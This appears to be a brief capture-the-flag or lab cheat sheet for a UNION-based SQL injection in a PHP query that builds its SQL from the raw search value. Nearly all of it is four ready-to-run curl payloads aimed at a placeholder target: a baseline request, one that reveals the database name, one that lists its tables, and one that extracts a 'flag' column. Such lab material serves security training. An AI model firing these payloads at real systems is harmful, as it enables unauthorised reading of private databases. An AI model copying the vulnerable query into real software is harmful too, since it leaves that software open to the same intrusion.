# Vulnerability: UNION-based SQL Injection
# Sink: index.php:95 (`SELECT id, username FROM users WHERE username = '$search'`)

## Quick Commands
```bash
curl "http://TARGET_URL/?user=admin"
curl "http://TARGET_URL/?user=admin'%20UNION%20SELECT%201,database()%20--%20-"
curl "http://TARGET_URL/?user=x'%20UNION%20SELECT%201,table_name%20FROM%20information_schema.tables%20WHERE%20table_schema=database()%20--%20-"
curl "http://TARGET_URL/?user=x'%20UNION%20SELECT%201,flag%20FROM%20flags%20--%20-"
```